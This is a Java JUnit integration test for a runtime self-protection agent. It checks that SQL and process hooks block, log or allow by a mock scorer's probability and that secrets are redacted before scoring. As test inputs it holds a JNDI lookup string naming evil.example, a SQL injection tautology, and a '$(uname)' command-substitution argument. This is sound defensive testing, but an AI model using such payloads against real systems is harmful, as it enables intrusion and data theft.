package io.ohmyrasp.agent.hook;

import static org.junit.jupiter.api.Assertions.assertDoesNotThrow;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertThrows;
import static org.junit.jupiter.api.Assertions.assertTrue;

import com.sun.net.httpserver.HttpServer;
import io.ohmyrasp.agent.log.JsonEventLogger;
import io.ohmyrasp.agent.runtime.AgentRuntime;
import io.ohmyrasp.agent.semantic.SemanticBrokerClient;
import io.ohmyrasp.agent.semantic.SemanticConfig;
import io.ohmyrasp.agent.semantic.SemanticDecisionEngine;
import java.io.ByteArrayOutputStream;
import java.io.OutputStream;
import java.io.PrintStream;
import java.net.InetSocketAddress;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.util.Collections;
import java.util.Enumeration;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;
import java.util.concurrent.atomic.AtomicReference;
import org.junit.jupiter.api.AfterEach;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;

final class SemanticHooksIntegrationTest {

  @AfterEach
  void cleanup() throws Exception {
    AgentRuntime.get().installDecisionModel(SemanticConfig.DISABLED);
    restoreStartUpSettings();
    SemanticDecisionEngine.sharedClient().resetCircuitBreaker();
    OhMyRaspHooks.reportTo(null);
    OhMyRaspHooks.exitHttpRequest();
    System.clearProperty("ohmyrasp.block");
  }

  private static void applyControl(String controlJson) throws Exception {
    java.lang.reflect.Method apply = AgentRuntime.class.getDeclaredMethod("apply", String.class);
    apply.setAccessible(true);
    assertTrue((Boolean) apply.invoke(AgentRuntime.get(), controlJson));
  }

  private static void restoreStartUpSettings() throws Exception {
    java.lang.reflect.Method restore =
        AgentRuntime.class.getDeclaredMethod("restoreStartUpSettings");
    restore.setAccessible(true);
    restore.invoke(AgentRuntime.get());
  }

  @Test
  void primarySqlHookBlocksAboveBlockThresholdLogsInMiddleBandAndAllowsBelowLogThreshold(
      @TempDir Path dir) throws Exception {
    AtomicReference<Double> probability = new AtomicReference<>(0.92d);
    final String token = "eval_token_xyz";
    final AtomicReference<String> lastDecryptedRequest = new AtomicReference<>("");
    HttpServer server = HttpServer.create(new InetSocketAddress("127.0.0.1", 0), 0);
    server.createContext(
        "/api/decision/challenge",
        exchange -> {
          String cn = exchange.getRequestHeaders().getFirst("X-OhMyRasp-Client-Nonce");
          String sn = "srv_nonce_" + System.nanoTime();
          String caps = "enc-v2,observe-v1";
          exchange.getResponseHeaders().set("X-OhMyRasp-Server-Nonce", sn);
          exchange.getResponseHeaders().set("X-OhMyRasp-Capabilities", caps);
          exchange
              .getResponseHeaders()
              .set(
                  "X-OhMyRasp-Server-Proof",
                  SemanticBrokerClient.computeChallengeProof(token, cn, sn, caps));
          exchange.getResponseHeaders().set("Content-Length", "0");
          exchange.sendResponseHeaders(200, -1);
          exchange.close();
        });
    final AtomicReference<String> lastObserveRequest = new AtomicReference<>("");
    server.createContext(
        "/api/decision/observe",
        exchange -> {
          String cn = exchange.getRequestHeaders().getFirst("X-OhMyRasp-Client-Nonce");
          String sn = exchange.getRequestHeaders().getFirst("X-OhMyRasp-Server-Nonce");
          byte[] cipherIn = exchange.getRequestBody().readAllBytes();
          SemanticBrokerClient.ExchangeKeys keys =
              SemanticBrokerClient.deriveExchangeKeys(token, cn, sn);
          byte[] plainIn = SemanticBrokerClient.hmacCtrXor(keys.encReqKey, cipherIn);
          String inStr = new String(plainIn, StandardCharsets.UTF_8);
          lastObserveRequest.set(inStr);
          String echoedObsId = "obs_test";
          int idStart = inStr.indexOf("\"observation_id\":\"");
          if (idStart >= 0) {
            int valStart = idStart + "\"observation_id\":\"".length();
            int valEnd = inStr.indexOf('"', valStart);
            if (valEnd > valStart) {
              echoedObsId = inStr.substring(valStart, valEnd);
            }
          }
          byte[] plainOut =
              ("{\"schema_version\":1,\"accepted\":true,\"observation_id\":\""
                      + echoedObsId
                      + "\",\"reason\":\"queued\"}")
                  .getBytes(StandardCharsets.UTF_8);
          byte[] cipherOut = SemanticBrokerClient.hmacCtrXor(keys.encResKey, plainOut);
          exchange.getResponseHeaders().set("Content-Type", "application/octet-stream");
          exchange.getResponseHeaders().set("X-OhMyRasp-Enc", SemanticBrokerClient.PROTOCOL_ENC_V2);
          exchange
              .getResponseHeaders()
              .set(
                  "X-OhMyRasp-Response-Proof",
                  SemanticBrokerClient.computeResponseProof(
                      keys.macKey, 202, "/api/decision/observe", cn, sn, cipherOut));
          exchange.sendResponseHeaders(202, cipherOut.length);
          try (OutputStream os = exchange.getResponseBody()) {
            os.write(cipherOut);
          }
        });
    server.createContext(
        "/api/decision/evaluate",
        exchange -> {
          String cn = exchange.getRequestHeaders().getFirst("X-OhMyRasp-Client-Nonce");
          String sn = exchange.getRequestHeaders().getFirst("X-OhMyRasp-Server-Nonce");
          byte[] cipherIn = exchange.getRequestBody().readAllBytes();
          SemanticBrokerClient.ExchangeKeys keys =
              SemanticBrokerClient.deriveExchangeKeys(token, cn, sn);
          byte[] plainIn = SemanticBrokerClient.hmacCtrXor(keys.encReqKey, cipherIn);
          lastDecryptedRequest.set(new String(plainIn, StandardCharsets.UTF_8));
          double p = probability.get();
          String decision = p >= 0.85d ? "block" : (p >= 0.50d ? "log" : "allow");
          String body =
              "{\"schema_version\":1,\"probability\":"
                  + p
                  + ",\"decision\":\""
                  + decision
                  + "\",\"provider\":\"jev\",\"model\":\"jev-latest\",\"cached\":false,\"degraded\":false}";
          byte[] plainOut = body.getBytes(StandardCharsets.UTF_8);
          byte[] cipherOut = SemanticBrokerClient.hmacCtrXor(keys.encResKey, plainOut);
          exchange.getResponseHeaders().set("Content-Type", "application/octet-stream");
          exchange.getResponseHeaders().set("X-OhMyRasp-Enc", SemanticBrokerClient.PROTOCOL_ENC_V2);
          exchange
              .getResponseHeaders()
              .set(
                  "X-OhMyRasp-Response-Proof",
                  SemanticBrokerClient.computeResponseProof(
                      keys.macKey, 200, "/api/decision/evaluate", cn, sn, cipherOut));
          exchange.sendResponseHeaders(200, cipherOut.length);
          try (OutputStream os = exchange.getResponseBody()) {
            os.write(cipherOut);
          }
        });
    server.start();
    try {
      Path log = dir.resolve("events.jsonl");
      PrintStream sink = new PrintStream(new ByteArrayOutputStream());
      OhMyRaspHooks.reportTo(
          JsonEventLogger.newForTesting(null, log.toString(), 0, true, sink, sink));
      System.setProperty("ohmyrasp.block", "true");

      String endpoint =
          "http://127.0.0.1:" + server.getAddress().getPort() + "/api/decision/evaluate";
      AgentRuntime.get()
          .installDecisionModel(
              new SemanticConfig(
                  true,
                  endpoint,
                  "eval_token_xyz",
                  0.85d,
                  0.50d,
                  1500,
                  false,
                  SemanticConfig.TRIGGER_SUSPICIOUS_MISS,
                  true,
                  SemanticConfig.ALL_HOOKS_MASK,
                  null,
                  null));

      // Static SQL detector misses on a query containing only an obfuscated SQL comment;
      // suspicious pre-filter catches sql_comment and asks the semantic broker.
      String suspiciousSql = "SELECT * FROM accounts WHERE status = 'pending' /* semantic-probe */";

      // 1. p = 0.92 -> BLOCK
      probability.set(0.92d);
      assertThrows(OhMyRaspBlockException.class, () -> OhMyRaspHooks.beforeSql(suspiciousSql));

      // 2. p = 0.65 -> Advisory LOG only (must NOT throw even when ohmyrasp.block=true!)
      probability.set(0.65d);
      assertDoesNotThrow(() -> OhMyRaspHooks.beforeSql(suspiciousSql));

      // 3. p = 0.12 -> ALLOW silently
      probability.set(0.12d);
      assertDoesNotThrow(() -> OhMyRaspHooks.beforeSql(suspiciousSql));

      List<String> lines = Files.readAllLines(log, StandardCharsets.UTF_8);
      assertTrue(
          lines.stream().anyMatch(l -> l.contains("sql_semantic_decision") && l.contains("\"action\":\"block\"") && l.contains("0.920")),
          "expected block event with 0.920 probability, got: " + lines);
      assertTrue(
          lines.stream().anyMatch(l -> l.contains("sql_semantic_decision") && l.contains("\"action\":\"log\"") && l.contains("0.650")),
          "expected advisory log event with 0.650 probability, got: " + lines);
      assertTrue(
          lines.stream().noneMatch(l -> l.contains("0.120")),
          "expected allow verdict below log_threshold to emit no event, got: " + lines);

      // 4. trigger_mode = adjudicate_findings with p = 0.05 downgrades deterministic block to advisory log.
      AgentRuntime.get()
          .installDecisionModel(
              new SemanticConfig(
                  true,
                  endpoint,
                  "eval_token_xyz",
                  0.85d,
                  0.50d,
                  1500,
                  false,
                  SemanticConfig.TRIGGER_ADJUDICATE_FINDINGS,
                  true,
                  SemanticConfig.ALL_HOOKS_MASK,
                  null,
                  null));
      probability.set(0.05d);
      assertDoesNotThrow(
          () -> OhMyRaspHooks.beforeSql("SELECT * FROM accounts WHERE id = 1 OR 1=1 --"));
      List<String> adjudicatedLines = Files.readAllLines(log, StandardCharsets.UTF_8);
      assertTrue(
          adjudicatedLines.stream()
              .anyMatch(
                  l ->
                      l.contains("sql_policy")
                          && l.contains("\"action\":\"log\"")
                          && l.contains("0.050")
                          && l.contains("\"semantic_adjudication\":\"allow\"")),
          "expected adjudicated downgrade log with 0.050 probability, got: " + adjudicatedLines);

      // 5. Form-body-derived parameters MUST NEVER leave the JVM to the semantic scorer (High #4).
      //    The finding is a request rule's, which reports on a copy of the request.
      lastDecryptedRequest.set("");
      probability.set(0.10d);
      OhMyRaspHooks.enterHttpRequest(
          new OhMyRaspHooksRequestBodyTest.FormRequest(
              Map.of(
                  "private_ssn", new String[] {"SSN-CANARY-8821"},
                  "q", new String[] {"${jndi:ldap://evil.example/a}"})),
          null);
      String sentOnRequest = lastDecryptedRequest.get();
      assertTrue(sentOnRequest.contains("request_jndi_lookup"), sentOnRequest);
      assertFalse(sentOnRequest.contains("SSN-CANARY-8821"), sentOnRequest);
      lastDecryptedRequest.set("");
      probability.set(0.10d);
      assertDoesNotThrow(
          () -> OhMyRaspHooks.beforeSql("SELECT * FROM accounts WHERE id = 1 OR 1=1 --"));
      String sentOnAdjudicate = lastDecryptedRequest.get();
      assertFalse(sentOnAdjudicate.isEmpty(), "expected adjudication request to be sent");
      assertFalse(
          sentOnAdjudicate.contains("SSN-CANARY-8821"),
          "form-body-derived parameter MUST NOT leave JVM on adjudication: " + sentOnAdjudicate);
      OhMyRaspHooks.exitHttpRequest();

      // 6. Multi-sink kill chain on one HTTP request sends preceding request_chain breadcrumbs
      //    to the command sink, and the next request on the same thread starts completely clean.
      AgentRuntime.get()
          .installDecisionModel(
              new SemanticConfig(
                  true,
                  endpoint,
                  token,
                  0.85d,
                  0.50d,
                  1500,
                  false,
                  SemanticConfig.TRIGGER_SUSPICIOUS_MISS,
                  true,
                  SemanticConfig.ALL_HOOKS_MASK,
                  null,
                  null));
      Object chainServletReq = new PeerRequest();
      OhMyRaspHooks.enterHttpRequest(chainServletReq, null);
      probability.set(0.60d);
      assertDoesNotThrow(() -> OhMyRaspHooks.beforeSql(suspiciousSql));
      lastDecryptedRequest.set("");
      probability.set(0.93d);
      assertThrows(
          OhMyRaspBlockException.class,
          () ->
              OhMyRaspHooks.beforeProcessBuilderStart(
                  new ProcessBuilder("/usr/bin/printf", "report $(uname)")));
      String cmdSent = lastDecryptedRequest.get();
      assertTrue(
          cmdSent.contains("\"request_chain\":[") && cmdSent.contains("\"hook\":\"sql\""),
          "second sink on same HTTP request must carry preceding sql breadcrumb: " + cmdSent);
      assertTrue(cmdSent.contains("\"uri\":\"/api/workflow\""), cmdSent);
      assertFalse(cmdSent.contains("203.0.113.7"), "the scorer is not told who sent the request: " + cmdSent);
      // The first twelve in the request's order, credentials redacted: Java8DecisionModelTest has the same.
      assertTrue(cmdSent.contains("\"headers\":{\"x-api-version\":\"2026-12\","
          + "\"authorization\":\"Bearer [redacted]\",\"cookie\":\"[redacted]\",\"x-3\":\"3\",\"x-4\":\"4\",\"x-5\":\"5\","
          + "\"x-6\":\"6\",\"x-7\":\"7\",\"x-8\":\"8\",\"x-9\":\"9\",\"x-10\":\"10\",\"x-11\":\"11\"}"), cmdSent);
      OhMyRaspHooks.exitHttpRequest();

      // Follow-up request on the same pooled thread starts with NO breadcrumbs from request 1.
      OhMyRaspHooks.enterHttpRequest(chainServletReq, null);
      lastDecryptedRequest.set("");
      probability.set(0.60d);
      assertDoesNotThrow(() -> OhMyRaspHooks.beforeSql(suspiciousSql));
      assertFalse(
          lastDecryptedRequest.get().contains("\"request_chain\""),
          "follow-up request on pooled thread must not inherit prior request_chain: "
              + lastDecryptedRequest.get());
      OhMyRaspHooks.exitHttpRequest();
      assertTrue(lastObserveRequest.get().isEmpty(), "block-mode probes stayed synchronous");

      // 7. Monitor-mode suspicious-miss routes automatically to async POST /api/decision/observe
      //    (202 Accepted), never blocks, and does not write a duplicate local spool event.
      int logCountBeforeObserve = Files.readAllLines(log, StandardCharsets.UTF_8).size();
      applyControl("{\"mode\":\"monitor\"}");
      OhMyRaspHooks.enterHttpRequest(chainServletReq, null);
      lastDecryptedRequest.set("");
      lastObserveRequest.set("");
      assertDoesNotThrow(() -> OhMyRaspHooks.beforeSql(suspiciousSql));
      OhMyRaspHooks.exitHttpRequest();
      assertTrue(
          lastDecryptedRequest.get().isEmpty(),
          "monitor-mode suspicious-miss must not call sync /evaluate: "
              + lastDecryptedRequest.get());
      String observed = lastObserveRequest.get();
      assertTrue(
          observed.contains("\"observation_id\":\"obs_")
              && observed.contains("\"observed_at\":\"")
              && observed.contains("\"request_seq\":1")
              && observed.contains("\"remote_addr\":\"203.0.113.7\"")
              && observed.contains("\"hook\":\"sql\""),
          "monitor-mode suspicious-miss must submit observe envelope: " + observed);
      assertTrue(
          Files.readAllLines(log, StandardCharsets.UTF_8).size() == logCountBeforeObserve,
          "daemon owns persistence for async observe — agent must not emit a duplicate local event");

      // 8. Operator policy "ignore" rule suppresses async /observe completely (no bypass!),
      //    and policy "log" rule routes to /observe even in BLOCK mode.
      String ignorePolicyJson =
          "{\"version\":\"1\",\"status\":\"active\",\"rules\":[{\"id\":\"r-ign\",\"name\":\"ign\",\"action\":\"ignore\",\"enabled\":true,\"conditions\":{\"algorithms\":[\"sql_semantic_decision\"]}}]}";
      AgentRuntime.get().installPolicy(io.ohmyrasp.agent.policy.AgentPolicy.parse(ignorePolicyJson), "agent-1");
      OhMyRaspHooks.enterHttpRequest(chainServletReq, null);
      lastDecryptedRequest.set("");
      lastObserveRequest.set("");
      assertDoesNotThrow(() -> OhMyRaspHooks.beforeSql(suspiciousSql));
      OhMyRaspHooks.exitHttpRequest();
      assertTrue(
          lastObserveRequest.get().isEmpty() && lastDecryptedRequest.get().isEmpty(),
          "policy ignore rule must suppress both /observe and /evaluate");

      applyControl("{\"mode\":\"block\"}");
      String logPolicyJson =
          "{\"version\":\"1\",\"status\":\"active\",\"rules\":[{\"id\":\"r-log\",\"name\":\"log\",\"action\":\"log\",\"enabled\":true,\"conditions\":{\"algorithms\":[\"sql_semantic_decision\"]}}]}";
      AgentRuntime.get().installPolicy(io.ohmyrasp.agent.policy.AgentPolicy.parse(logPolicyJson), "agent-1");
      OhMyRaspHooks.enterHttpRequest(chainServletReq, null);
      lastDecryptedRequest.set("");
      lastObserveRequest.set("");
      assertDoesNotThrow(() -> OhMyRaspHooks.beforeSql(suspiciousSql));
      OhMyRaspHooks.exitHttpRequest();
      assertTrue(
          lastDecryptedRequest.get().isEmpty(),
          "policy log-only rule must not stall on sync /evaluate in BLOCK mode");
      assertTrue(
          lastObserveRequest.get().contains("\"hook\":\"sql\""),
          "policy log-only rule must route to async /observe even in BLOCK mode");
      AgentRuntime.get().installPolicy(io.ohmyrasp.agent.policy.AgentPolicy.empty(), "");
    } finally {
      server.stop(0);
    }
  }

  /**
   * A request that names its peer and has fourteen headers. Public: the agent reads it by reflection, as a
   * container's.
   */
  public static final class PeerRequest {
    private final Map<String, String> headers = new LinkedHashMap<>();

    PeerRequest() {
      headers.put("X-Api-Version", "2026-12");
      headers.put("Authorization", "Bearer hunter2-Secret");
      headers.put("Cookie", "JSESSIONID=0123456789ABCDEF");
      for (int i = 3; i < 14; i++) headers.put("X-" + i, String.valueOf(i));
    }

    public Enumeration<String> getHeaderNames() { return Collections.enumeration(headers.keySet()); }
    public String getHeader(String name) { return headers.get(name); }
    public String getMethod() { return "POST"; }
    public String getRequestURI() { return "/api/workflow"; }
    public String getQueryString() { return ""; }
    public Map<String, String[]> getParameterMap() { return Map.of(); }
    public String getRemoteAddr() { return "203.0.113.7"; }
  }
}
